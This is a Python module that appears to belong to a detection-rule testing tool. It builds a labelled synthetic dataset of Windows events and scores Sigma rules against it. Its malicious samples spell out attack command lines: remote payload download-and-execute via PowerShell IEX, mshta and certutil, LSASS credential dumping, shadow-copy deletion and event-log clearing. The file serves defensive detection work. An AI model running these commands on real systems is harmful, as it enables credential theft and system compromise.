"""Labelled LAB dataset for detection rule testing. Synthetic, clearly identified, never stored as telemetry.

Each event carries `labels` (ATT&CK technique ids it represents) and, for the bundled library rules, `expect`
(the Sigma rule ids that should fire on it: explicit ground truth). For other rules the expected matches are derived
from technique labels. Benign events (labels=[]) measure false positives.
"""
from __future__ import annotations

from datetime import UTC, datetime, timedelta

BASE = datetime(2026, 1, 15, 9, 0, tzinfo=UTC)


def _e(i: int, minutes: int, labels: list[str], expect: tuple[str, ...] = (), **kw) -> dict:
    return {"id": f"lab-{i}", "ts": BASE + timedelta(minutes=minutes), "source": "lab", "labels": labels, "expect": list(expect), **kw}


LAB_EVENTS: list[dict] = [
    # benign process activity
    _e(1, 0, [], category="process", host="ws-01", user="CORP\\alice", process_name="powershell.exe", parent_process="explorer.exe",
       command_line="powershell.exe -NoProfile Get-ChildItem C:\\Users\\alice"),
    _e(2, 1, [], category="process", host="ws-01", user="CORP\\alice", process_name="winword.exe", parent_process="explorer.exe",
       command_line="\"C:\\Program Files\\Microsoft Office\\WINWORD.EXE\" report.docx"),
    _e(3, 2, [], category="process", host="srv-01", user="NT AUTHORITY\\SYSTEM", process_name="powershell.exe", parent_process="ccmexec.exe",
       command_line="powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\inventory.ps1"),
    _e(4, 3, [], category="process", host="ws-02", user="CORP\\bob", process_name="certutil.exe", parent_process="cmd.exe",
       command_line="certutil -hashfile setup.msi SHA256"),
    # malicious
    _e(10, 10, ["T1059.001", "T1027", "T1204"], expect=('onx-0001', 'onx-0002'), category="process", host="ws-03", user="CORP\\carol", process_name="powershell.exe", parent_process="winword.exe",
       command_line="powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"),
    _e(11, 10, ["T1566.001", "T1204"], expect=('onx-0002',), category="process", host="ws-03", user="CORP\\carol", process_name="cmd.exe", parent_process="winword.exe",
       command_line="cmd.exe /c powershell -nop -w hidden -enc SQBFAFgA"),
    _e(12, 12, ["T1059.001", "T1105"], category="process", host="ws-03", user="CORP\\carol", process_name="powershell.exe", parent_process="cmd.exe",
       command_line="powershell -w hidden IEX (New-Object Net.WebClient).DownloadString('http://update-check.example/a.ps1')"),
    _e(13, 20, ["T1003.001", "T1003"], expect=('onx-0003',), category="process", host="srv-02", user="CORP\\svc-backup", process_name="rundll32.exe", parent_process="cmd.exe",
       command_line="rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\lsass.dmp full"),
    _e(14, 22, ["T1003.001", "T1003"], expect=('onx-0003',), category="process", host="srv-02", user="CORP\\svc-backup", process_name="procdump64.exe", parent_process="cmd.exe",
       command_line="procdump64.exe -accepteula -ma lsass.exe C:\\Temp\\l.dmp"),
    _e(15, 30, ["T1490", "T1486"], expect=('onx-0004',), category="process", host="srv-03", user="CORP\\admin2", process_name="vssadmin.exe", parent_process="cmd.exe",
       command_line="vssadmin.exe delete shadows /all /quiet"),
    _e(16, 31, ["T1070.001"], expect=('onx-0005',), category="process", host="srv-03", user="CORP\\admin2", process_name="wevtutil.exe", parent_process="cmd.exe",
       command_line="wevtutil cl Security"),
    _e(17, 33, ["T1053.005"], expect=('onx-0008',), category="process", host="ws-03", user="CORP\\carol", process_name="schtasks.exe", parent_process="powershell.exe",
       command_line="schtasks /create /tn Updater /tr C:\\Users\\carol\\AppData\\Local\\Temp\\u.exe /sc onlogon"),
    _e(18, 35, ["T1218.005", "T1218"], expect=('onx-0007',), category="process", host="ws-04", user="CORP\\dave", process_name="mshta.exe", parent_process="explorer.exe",
       command_line="mshta.exe http://cdn-files.example/payload.hta"),
    _e(19, 36, ["T1105"], expect=('onx-0007',), category="process", host="ws-04", user="CORP\\dave", process_name="certutil.exe", parent_process="cmd.exe",
       command_line="certutil.exe -urlcache -split -f http://cdn-files.example/x.exe C:\\Users\\Public\\x.exe"),
] + [
    _e(40 + i, 40 + i, ["T1110", "T1110.003"], expect=("onx-0006",), category="logon", host="dc-01", user=f"CORP\\user{i}", src_ip="10.20.0.99",
       action="winsec_4625_type3") for i in range(10)
]


_HIDDEN = {"labels", "expect"}


def _sigma_id(content: str) -> str | None:
    for line in (content or "").splitlines():
        if line.startswith("id:"):
            return line.split(":", 1)[1].strip()
    return None


def lab_events_for_rule(rule) -> tuple[list[dict], list[str]]:
    """Expected matches for a rule. Library rules use the explicit `expect` ground truth; ARTEX proposals
    (onx-artex-*) are tested on the lab set plus their own labelled samples. Other rules expect the lab
    events whose labels cover every ATT&CK technique of the rule (sub-techniques may match their parent), falling back
    to any overlap when no event covers the full set."""
    events = [{k: v for k, v in e.items() if k not in _HIDDEN} for e in LAB_EVENTS]
    sid = _sigma_id(getattr(rule, "content", "") or "")
    if sid and any(sid in e["expect"] for e in LAB_EVENTS):
        return events, [e["id"] for e in LAB_EVENTS if sid in e["expect"]]
    if sid and sid.startswith("onx-artex-"):
        # ARTEX proposals: their labelled samples added to the lab set; nothing in the lab set may match
        from onx.detection import artex
        prop = artex.by_id(sid)
        if prop is not None:
            extra, expected = artex.samples(prop)
            return [*events, *extra], expected
    techniques = {t.upper() for t in (rule.mitre_techniques or [])}

    def labels(e: dict) -> set[str]:
        ls = {lab.upper() for lab in e["labels"]}
        return ls | {lab.split(".")[0] for lab in ls}

    expected = [e["id"] for e in LAB_EVENTS if techniques and techniques <= labels(e)]
    if not expected and techniques:
        parents = {t.split(".")[0] for t in techniques}
        expected = [e["id"] for e in LAB_EVENTS if labels(e) & (techniques | parents)]
    return events, expected


def run_lab_test(rule) -> dict:
    """Test a stored rule against this lab dataset and record the outcome on the rule (caller commits)."""
    from onx.detection.engine import test_rule
    from onx.models import utcnow
    events, expected = lab_events_for_rule(rule)
    res = test_rule(rule.content, events, expected)
    rule.last_test = {"ts": utcnow().isoformat(), "mode": "lab", "events": res["events_tested"], "matches": len(res["matched_event_ids"]),
                      "passed": res.get("passed"), "precision": res.get("precision"), "recall": res.get("recall")}
    return res
